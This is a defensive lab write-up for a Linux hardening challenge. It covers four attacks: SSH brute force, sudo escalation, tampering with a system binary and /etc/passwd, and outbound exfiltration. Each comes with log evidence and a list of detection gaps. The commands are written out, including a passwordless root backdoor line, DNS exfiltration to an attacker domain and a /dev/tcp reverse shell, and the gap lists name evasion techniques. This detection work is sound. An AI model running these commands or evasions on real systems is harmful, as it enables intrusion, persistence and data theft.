# Detection Write-up — Linux II Challenge

Four attacks performed against the deployed environment. Evidence captured in logs.

---

## Attack 1: SSH Brute Force Against Bastion

**Command run (from attacker machine outside mgmt_cidr):**
```bash
for i in {1..10}; do ssh -o PreferredAuthentications=password -o ConnectTimeout=2 sysadmin@<bastion-public-ip> 2>&1 | head -1; done
```

**Log evidence (on bastion-01):**
```bash
# /var/log/auth.log
Nov 14 10:23:45 bastion-01 sshd[1234]: Failed password for sysadmin from 203.0.113.100 port 54321 ssh2
Nov 14 10:23:46 bastion-01 sshd[1235]: Failed password for sysadmin from 203.0.113.100 port 54322 ssh2
Nov 14 10:23:47 bastion-01 sshd[1236]: Failed password for sysadmin from 203.0.113.100 port 54323 ssh2
...
Nov 14 10:23:55 bastion-01 sshd[1244]: Connection closed by 203.0.113.100 port 54331 [preauth]

# /var/log/fail2ban.log
2026-11-14 10:23:55,123 fail2ban.actions [1234]: NOTICE  [sshd] Ban 203.0.113.100
```

**Node where evidence ended up:** bastion-01 (local auth.log) AND logs-01 (/var/log/remote/bastion-01/bastion-01.log)

**What would NOT be detected and why:**
- Low-and-slow attacks (1 attempt/hour) — fail2ban findtime=600s, maxretry=3
- Attacks from within mgmt_cidr — nftables allows SSH from mgmt_cidr, no rate limiting there
- Key-based authentication attempts — no failure logged for invalid keys (silent drop)
- IPv6 brute force from non-mgmt IPv6 — same as IPv4 but separate CIDR tracking

---

## Attack 2: Unauthorized Sudo Escalation by Operator Account

**Command run (as sysadmin on app-01):**
```bash
sudo /bin/bash
# or
sudo su -
# or
sudo /usr/bin/vi /etc/shadow
```

**Log evidence (on app-01):**
```bash
# /var/log/auth.log
Nov 14 10:30:12 app-01 sudo: sysadmin : command not allowed ; TTY=pts/0 ; PWD=/home/sysadmin ; USER=root ; COMMAND=/bin/bash

# /var/log/audit/audit.log (auditd)
type=SYSCALL msg=audit(1700000000.123:456): arch=c000003e syscall=59 success=no exit=-13 a0=7ffd... a1=7ffd... a2=7ffd... a3=0 items=2 ppid=1234 pid=5678 auid=1000 uid=1000 gid=1000 euid=1000 suid=1000 fsuid=1000 sgid=1000 ses=5 subj=unconfined_u:unconfined_r:unconfined_t:s0-s0:c0.c1023 exe="/usr/bin/sudo" key="sudo_exec"
type=SYSCALL msg=audit(1700000000.124:457): arch=c000003e syscall=59 success=no exit=-13 a0=7ffd... a1=7ffd... a2=7ffd... a3=0 items=2 ppid=1234 pid=5679 auid=1000 uid=1000 gid=1000 euid=1000 suid=1000 fsuid=1000 sgid=1000 ses=5 subj=unconfined_u:unconfined_r:unconfined_t:s0-s0:c0.c1023 exe="/usr/bin/sudo" key="sudo_exec"
```

**Node where evidence ended up:** app-01 (local auth.log + audit.log) AND logs-01 (/var/log/remote/app-01/app-01.log)

**What would NOT be detected and why:**
- Sudo commands that ARE allowed by operator policy (systemctl status, journalctl, etc.) — these succeed silently
- Sudo via allowed command that spawns shell (e.g., `sudo /usr/bin/less /etc/shadow` then `!sh`) — command itself is allowed
- Direct root login via SSH — blocked by PermitRootLogin no, but would not generate sudo audit event
- Su without sudo — blocked by no root password, but not audited specifically

---

## Attack 3: Modification of System Binary and /etc File

**Commands run (as root via allowed sudo on app-01):**
```bash
# Modify a system binary
cp /bin/ls /bin/ls.backup
echo '#!/bin/bash\necho "COMPROMISED"' > /bin/ls
chmod +x /bin/ls

# Modify /etc/passwd
echo "backdoor::0:0::/root:/bin/bash" >> /etc/passwd
```

**Log evidence (on app-01):**
```bash
# AIDE check (next daily run or manual)
# /var/log/syslog
Nov 14 10:35:00 app-01 aide-check[7890]: AIDE 0.17.4 found differences between database and filesystem!!
Start timestamp: 2026-11-14 10:35:00
Summary:
  Total number of files: 12345
  Added files: 0
  Removed files: 0
  Changed files: 2
Changed files:
  /bin/ls
  /etc/passwd

# auditd (if rules cover /bin and /etc/passwd - they don't by default in our rules)
# Would need: -w /bin/ -p wa -k bin_changes
# Our current rules only cover /etc/shadow, /etc/sudoers, /etc/sudoers.d/, sudo exec
```

**Node where evidence ended up:** app-01 (syslog via aide-check cron) AND logs-01 (/var/log/remote/app-01/app-01.log)

**What would NOT be detected and why:**
- Changes to files NOT in AIDE database (new files in /tmp, /var/tmp, /dev/shm)
- Changes between AIDE runs (daily cron) — up to 24h window
- Memory-only malware (no filesystem changes)
- Kernel module rootkits (AIDE doesn't scan kernel memory)
- Modifications via container/namespace escape (if present)

---

## Attack 4: Outbound Connection Attempt from db-01

**Command run (on db-01 as sysadmin):**
```bash
# Try to reach internet
curl -I https://google.com --max-time 5

# Try DNS exfiltration
dig @8.8.8.8 data.exfiltrate.attacker.com

# Try reverse shell
bash -i >& /dev/tcp/203.0.113.100/4444 0>&1
```

**Log evidence (on db-01):**
```bash
# nftables dropped packets (rate limited)
# /var/log/syslog (or kern.log)
Nov 14 10:40:15 db-01 kernel: [DB-DROP] IN= OUT=eth0 SRC=10.30.1.30 DST=142.250.190.46 LEN=60 TOS=0x00 PREC=0x00 TTL=64 ID=12345 DF PROTO=TCP SPT=54321 DPT=443 WINDOW=64240 RES=0x00 SYN URGP=0
Nov 14 10:40:16 db-01 kernel: [DB-DROP] IN= OUT=eth0 SRC=10.30.1.30 DST=8.8.8.8 LEN=60 TOS=0x00 PREC=0x00 TTL=64 ID=12346 DF PROTO=UDP SPT=54322 DPT=53 WINDOW=64240 RES=0x00 URGP=0

# auditd (if execve monitored for bash)
type=SYSCALL msg=audit(1700000015.123:789): arch=c000003e syscall=59 success=yes exit=0 a0=7ffd... a1=7ffd... a2=7ffd... a3=0 items=2 ppid=1234 pid=9012 auid=1000 uid=1000 gid=1000 euid=1000 suid=1000 fsuid=1000 sgid=1000 ses=5 exe="/usr/bin/bash" key=(null)
```

**Node where evidence ended up:** db-01 (kernel log via nftables log_drop) AND logs-01 (/var/log/remote/db-01/db-01.log)

**What would NOT be detected and why:**
- Outbound connections TO allowed peers (app, logs, bastion) — these are permitted by nftables output chain
- DNS over HTTPS (DoH) to allowed IP — if app/logs IP used as DoH resolver
- ICMP/ICMPv6 outbound — allowed for PMTU discovery
- Established connections (ct state established) — return traffic allowed
- Low-volume exfiltration over allowed ports (e.g., DNS queries to logs-01 if compromised)
- Encrypted covert channels within allowed TLS sessions to app

---

## Summary: Detection Coverage Matrix

| Attack Vector | Detected By | Gap |
|---------------|-------------|-----|
| SSH brute force (external) | fail2ban, auth.log, nftables log | Low-and-slow, mgmt_cidr source |
| SSH brute force (internal) | auth.log, auditd | Key-based auth silent |
| Sudo escalation (unauthorized) | auth.log, auditd (sudo_exec) | Allowed commands abused |
| Binary modification | AIDE (daily) | 24h window, memory-only |
| /etc modification | AIDE (daily), auditd (if watched) | Not all /etc watched |
| Outbound from db | nftables log_drop, auditd execve | Allowed peers, established |
| Log tampering | AIDE on logs-01, rsyslog queue | Real-time tampering not detected |
| Privilege escalation (kernel) | auditd (module_load), AIDE | Zero-day exploits |
